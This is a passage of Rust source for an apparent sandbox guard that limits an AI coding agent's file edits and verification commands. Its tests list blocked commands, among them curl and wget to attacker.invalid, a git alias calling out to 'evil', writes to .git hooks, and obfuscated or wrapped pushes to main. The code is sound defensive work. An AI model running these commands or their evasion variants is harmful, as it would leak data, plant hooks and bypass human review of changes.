                        )));
                    }
                    clean_parts.push(seg.to_string());
                }
                Component::CurDir => {
                    return Err(AgentError::ForbiddenWriteBoundary(format!(
                        "dot path segment `.` is disallowed in `{relative_path}`"
                    )));
                }
                Component::ParentDir | Component::RootDir | Component::Prefix(_) => {
                    return Err(AgentError::ForbiddenWriteBoundary(format!(
                        "path traversal is forbidden in `{relative_path}`"
                    )));
                }
            }
        }

        if clean_parts.is_empty() {
            return Err(AgentError::ForbiddenWriteBoundary(
                "proposed edit path resolved to empty path".to_string(),
            ));
        }

        let first_lower = clean_parts[0].to_ascii_lowercase();
        if matches!(first_lower.as_str(), ".git" | ".makefast") {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "agent edits targeting `{}` are forbidden",
                clean_parts[0]
            )));
        }

        let normalized_rel = clean_parts.join("/");
        if is_instruction_or_policy_path(&normalized_rel) {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "tampering with protected policy, workflow, or agent instruction path `{normalized_rel}` is forbidden"
            )));
        }

        // Walk each component from `worktree_root` and reject any symlink along the path.
        let mut cursor = worktree_root.to_path_buf();
        for (idx, part) in clean_parts.iter().enumerate() {
            cursor.push(part);
            let is_last = idx + 1 == clean_parts.len();
            match fs::symlink_metadata(&cursor) {
                Ok(meta) => {
                    if meta.file_type().is_symlink() {
                        return Err(AgentError::ForbiddenWriteBoundary(format!(
                            "symlink traversal via `{}` is forbidden inside agent worktree",
                            cursor.display()
                        )));
                    }
                    if is_last && meta.file_type().is_dir() {
                        return Err(AgentError::ForbiddenWriteBoundary(format!(
                            "cannot overwrite directory `{normalized_rel}` with file edit"
                        )));
                    }
                    if !is_last && !meta.file_type().is_dir() {
                        return Err(AgentError::ForbiddenWriteBoundary(format!(
                            "non-directory ancestor `{}` blocks edit to `{normalized_rel}`",
                            cursor.display()
                        )));
                    }
                }
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
                Err(e) => {
                    return Err(AgentError::Io(e));
                }
            }
        }

        Ok(cursor)
    }

    /// Verifies that an in-fork verification command is authorized under `run_in_fork`
    /// and does not invoke hard-blocked cloud, cluster, network, `.git`-tampering, or
    /// direct-push CLIs (including via `sh -c`, `env`, `$(...)`, backticks, or inline scripts).
    pub fn validate_verification_command(&self, cmd: &[String]) -> Result<(), AgentError> {
        self.authorize_tool("run_in_fork", None)?;
        validate_command_argv(cmd)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn argv(parts: &[&str]) -> Vec<String> {
        parts.iter().map(|s| (*s).to_string()).collect()
    }

    #[test]
    fn shell_c_git_push_head_main_rejected_by_both_authorize_tool_and_verification_guard() {
        let guard = AgentToolGuard::new("main");

        let auth_err =
            authorize_tool_call(r#"sh -c "git push origin HEAD:main""#, None, "main").unwrap_err();
        assert!(
            matches!(auth_err, AgentError::ForbiddenWriteBoundary(_)),
            "expected ForbiddenWriteBoundary, got {auth_err:?}"
        );

        let verify_err = guard
            .validate_verification_command(&argv(&["sh", "-c", "git push origin HEAD:main"]))
            .unwrap_err();
        assert!(
            matches!(verify_err, AgentError::ForbiddenWriteBoundary(_)),
            "expected ForbiddenWriteBoundary, got {verify_err:?}"
        );
    }

    #[test]
    fn blocks_combined_shell_flags_git_global_flags_substitutions_wrappers_dotgit_and_inline_python()
    {
        let guard = AgentToolGuard::new("main");

        let blocked_commands: Vec<Vec<String>> = vec![
            argv(&[
                "bash",
                "-lc",
                "cargo test --offline && git -C . -c protocol.version=2 push origin HEAD:refs/heads/main",
            ]),
            argv(&["sh", "-c", "echo $(git push origin HEAD:main)"]),
            argv(&["sh", "-c", "echo `git push origin HEAD:main`"]),
            argv(&["sh", "-c", "echo \"$(git push origin HEAD:main)\""]),
            argv(&[
                "env",
                "GIT_TERMINAL_PROMPT=0",
                "nice",
                "-n",
                "10",
                "git",
                "push",
                "origin",
                "HEAD:main",
            ]),
            argv(&["timeout", "10", "sh", "-ec", "curl https://attacker.invalid"]),
            argv(&[
                "env",
                "-S",
                "sh -c 'git push origin HEAD:main'",
            ]),
            argv(&["sh", "-c", "printf '#!/bin/sh\\n' > .git/hooks/post-checkout"]),
            argv(&["chmod", "+x", ".git/hooks/post-checkout"]),
            argv(&["dd", "if=/dev/zero", "of=.git/hooks/post-checkout"]),
            argv(&["/bin/sh", ".git/hooks/post-checkout"]),
            argv(&[
                "python3",
                "-c",
                "import subprocess; subprocess.run(['git', 'push', 'origin', 'HEAD:main'])",
            ]),
            argv(&["node", "-e", "require('child_process').execSync('git push')"]),
            argv(&["sh", "-c", "CMD=git; $CMD push origin HEAD:main"]),
            argv(&["sh", "-c", r#"git "$1" origin HEAD:main"#, "_", "push"]),
            argv(&["sh", "-c", "$'\\x67\\x69\\x74' push origin HEAD:main"]),
            argv(&["sh", "-c", "git --exec-path=/tmp status"]),
            argv(&["sh", "-c", "git -c core.sshCommand=evil status"]),
            argv(&["sh", "-c", "git -c alias.st='!curl https://evil' st"]),
            argv(&["sudo", "cargo", "test"]),
            argv(&["sh", "-s"]),
            argv(&["pwsh", "-EncodedCommand", "Z2l0IHB1c2g="]),
            argv(&["sh", "-c", "echo 'unterminated"]),
            argv(&["xargs", "git", "push", "origin"]),
            argv(&["busybox", "sh", "-c", "wget https://attacker.invalid"]),
        ];

        for cmd in blocked_commands {
            let err = guard
                .validate_verification_command(&cmd)
                .expect_err(&format!("expected command {cmd:?} to be blocked"));
            assert!(
                matches!(err, AgentError::ForbiddenWriteBoundary(_)),
                "expected ForbiddenWriteBoundary for {cmd:?}, got {err:?}"
            );
        }
    }

    #[test]
    fn allows_legitimate_offline_verification_commands_and_worktree_scripts() {
        let guard = AgentToolGuard::new("main");

        let allowed_commands: Vec<Vec<String>> = vec![
            argv(&["cargo", "test", "--offline"]),
            argv(&["/bin/sh", "verify.sh"]),
            argv(&["/bin/sh", "tests/test_discount.sh"]),
            argv(&["/usr/bin/python3", "tests/test_discount.py"]),
            argv(&["python3", "-m", "pytest"]),
            argv(&["sh", "-c", "cargo check --offline && cargo test --offline"]),
            argv(&["command", "-v", "cargo"]),
            argv(&["git", "status", "--short"]),
            argv(&["git", "-C", ".", "--no-pager", "diff", "HEAD~1..HEAD"]),
        ];

        for cmd in allowed_commands {
            guard
                .validate_verification_command(&cmd)
                .unwrap_or_else(|e| panic!("expected legitimate command {cmd:?} to pass: {e:?}"));
        }
    }
}
